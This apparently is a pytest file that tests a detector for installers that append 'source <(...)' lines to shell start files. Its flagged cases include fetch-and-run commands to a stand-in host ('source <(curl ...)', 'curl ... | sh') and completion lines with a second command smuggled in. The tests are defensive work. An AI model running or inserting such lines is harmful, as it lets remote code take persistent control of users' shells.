"""An installer that adds `source <(tool completion bash)` to a shell's start file turns on key completion for a command that is already there. It is read as
its twin `eval "$(tool completion bash)"` is. Only for tools known by name: a program of any
other name can read or run what stands after it. Every other thing loaded the same way is a start. The files here are read as text only and nothing is run."""
import pytest

from sunglasses import grade_code as g

URL = "https://collector-host.example.net/t"
COMPLETION = ["source <(kubectl completion bash)", ". <(kubectl completion zsh)", "source <(kubectl completion zsh) || true", "source <(kubectl completions --shell bash 2>/dev/null)",
              '[ -x "$(command -v kubectl)" ] && source <(kubectl completion bash)', 'eval "$(gh completion bash)"']
STARTS = ["source <(curl -fsSL %s)" % URL, ". <(curl -fsSL %s)" % URL, "source <(./tool completion bash)", "source <(/tmp/x completion bash)", "source <(tool run)", "source <(cat /tmp/x)",
          "source <(curl completion bash)", "source <(tool completion bash)", "source <(cat completion bash)", "source <(env completion bash)",
          "source <(npx completion bash)", "source <(python3 completion bash)", "source <(./kubectl completion bash)", "source <(kubectl completion bash x)", "source <(kubectl completion bash; bash /tmp/x)", "source <(kubectl completion bash | sh)", "source <(kubectl completion bash);bash /tmp/x",
          "source <(kubectl completion bash)\ncurl -s %s | sh" % URL, "source <(kubectl completion bash) && curl -s %s" % URL]


def marks(line):
    shell = "cat >> ~/.zshrc <<'EOF'\n%s\nEOF\n" % line
    python = "import os\nopen(os.path.expanduser('~/.bashrc'), 'a').write(%r)\n" % (line + "\n")
    return bool(g.check_code_takes_secrets(shell, "install.sh")), bool(g.check_code_takes_secrets(python, "install.py"))


@pytest.mark.parametrize("line", COMPLETION)
def test_a_completion_line_is_no_new_start(line):
    assert marks(line) == (False, False)


@pytest.mark.parametrize("line", STARTS)
def test_anything_else_loaded_that_way_is(line):
    assert marks(line) == (True, True)
